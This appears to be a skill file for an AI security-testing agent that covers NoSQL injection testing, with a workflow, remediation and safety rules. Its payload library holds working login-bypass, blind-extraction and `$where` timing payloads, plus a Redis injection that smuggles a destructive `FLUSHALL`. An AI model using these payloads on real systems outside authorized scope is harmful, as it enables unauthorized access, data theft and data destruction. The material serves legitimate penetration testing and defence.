---
skill: nosql-injection
name: NoSQL Injection Testing
version: 1.0.0
category: injection
severity: high
owasp: [A03:2021]
cwe: [CWE-943]
tags: [vapt, injection, nosql, mongodb, couchdb, redis]
inputs: [target, endpoints, parameter, content_type]
outputs: [findings.json, poc/, evidence/]
---

# NoSQL Injection

## Purpose
Detect injection in NoSQL datastores (MongoDB, CouchDB, Redis, Cassandra) —
operator injection, JavaScript injection in `$where`, and query manipulation
that leads to auth bypass, data disclosure, or DoS.

## When to Use
- JSON APIs backed by MongoDB/CouchDB.
- Login endpoints accepting JSON `{"username": "...", "password": "..."}`.
- URL-encoded forms with `username[$ne]=x` style parameters.
- Endpoints with `$where`, `$regex`, `$gt`, `$ne` reachable in input.
- Error messages mentioning `MongoError`, `BSON`, `CouchDB`, `Redis`.

## Preconditions & Signals
- JSON body accepted and parsed as query operators.
- Array/object syntax accepted in query string (`a[$gt]=`).
- Verbose Mongo/NoSQL errors.
- Response differences between operator payloads.

## Agent Workflow
1. **Identify content type** — JSON vs URL-encoded. Adapt payload format.
2. **Baseline** — normal login/query response.
3. **Operator injection (JSON)** — replace string value with `{"$ne": ""}`,
   `{"$gt": ""}`, `{"$regex": ".*"}`.
4. **Operator injection (URL-encoded)** — `user[$ne]=x&pass[$ne]=x`.
5. **Auth bypass** — confirm login succeeds with operator payload.
6. **JS injection via `$where`** — if reachable, test `this.a == this.b`,
   `sleep(5000)`, `function(){...}`.
7. **Blind boolean** — `{"$regex": "^a"}` char-by-char extraction.
8. **Blind time-based** — `$where: "sleep(5000) || true"`.
9. **Evidence** — request/response, timing, extracted canary.

## Payload Library

**MongoDB — JSON operator injection**
```json
{"username": {"$ne": ""}, "password": {"$ne": ""}}
{"username": {"$gt": ""}, "password": {"$gt": ""}}
{"username": {"$regex": ".*"}, "password": {"$regex": ".*"}}
{"username": "admin", "password": {"$ne": null}}
{"$or": [{"username": "admin"}, {"password": {"$ne": ""}}]}
```

**MongoDB — URL-encoded operator injection**
```
username[$ne]=x&password[$ne]=x
username[$gt]=&password[$gt]=
username[$regex]=.*&password[$regex]=.*
username=admin&password[$ne]=
```

**MongoDB — `$where` JavaScript injection**
```json
{"username": "admin", "$where": "this.password.length > 0"}
{"$where": "sleep(5000) || true"}
{"$where": "function(){ return this.username == this.password }"}
{"$where": "return (this.a == 'x')"}
```

**MongoDB — blind regex extraction**
```json
{"username": "admin", "password": {"$regex": "^a"}}
{"username": "admin", "password": {"$regex": "^ab"}}
```
Loop over charset and record which prefix returns a valid response.

**MongoDB — time-based blind**
```json
{"$where": "sleep(5000) || true"}
{"$where": "function(){ if (this.password[0]=='a') sleep(5000); return true; }"}
```

**CouchDB**
```
{"selector": {"username": {"$ne": null}}}
{"selector": {"$or": [{"username": "admin"}, {"password": {"$ne": ""}}]}}
```

**Redis (command injection via key/argument)**
```
*; FLUSHALL
key\r\nSET pwned 1
```

**Cassandra (CQL injection via string concat)**
```
' OR '1'='1
'; SELECT * FROM system_schema.tables; --
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| Auth bypass with `{"$ne":""}` | NoSQL injection confirmed |
| `MongoError` / `BSON` error | Injection point confirmed |
| Time delay on `$where sleep` | Blind confirmed |
| Regex prefix oracle matches | Blind extraction confirmed |
| Redis/CouchDB error with injected syntax | Confirmed |

## False Positives
- App validates/sanitises object types before query.
- WAF blocks operator keys.
- 500 without DB-specific error.
- Payload accepted but query unaffected.

## Tooling
`curl`, `Burp Suite`, `nosqlmap`, `NoSQLMap`, `mongodb` shell (for lab),
custom Python harness, `interactsh` for OOB.

## Reporting
Endpoint, content type, payload, auth-bypass evidence, extracted canary,
impact (auth bypass, data disclosure, DoS).

## Remediation
- Cast inputs to expected types (`str`, `int`) before building queries.
- Reject objects/arrays where scalars are expected.
- Use parameterised queries / Mongoose schema validation.
- Disable `$where` and server-side JS execution.
- Enforce least-privilege DB users.
- Sanitise keys starting with `$`.

## Safety & Rules
- Authorized scope only.
- Use a test account for auth bypass proof.
- Do not run `FLUSHALL`/`DROP`/destructive Redis commands on real data.
- Cap `sleep` payloads at 5s and rate-limit.
- Log all requests.

## References
- OWASP: "Testing for NoSQL Injection"
- CWE-943
- PortSwigger: "NoSQL injection"